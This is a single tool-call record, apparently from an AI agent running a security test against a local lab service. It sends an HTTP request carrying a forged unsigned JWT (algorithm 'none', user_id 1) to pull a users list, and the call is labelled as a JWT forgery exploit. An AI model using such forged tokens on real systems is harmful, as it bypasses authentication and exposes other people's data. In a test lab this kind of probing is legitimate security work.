# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, force stop if \u003e10s","directly_call_identifier":"exploit_jwt_forgery_and_extract_data","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJhbGciOiAibm9uZSJ9.eyJ1c2VyX2lkIjoxfQ.","method":"GET","timeout":15,"url":"http://127.0.0.1:32788/api/v1/users"},"identifier":"probe_api_users_with_forged_jwt_11","next_movements":[{"id":"shift_to_jwt_forgery_and_traffic_interception","op":"doing"},{"id":"fix_batch_req_param_url","op":"doing"}]}
```

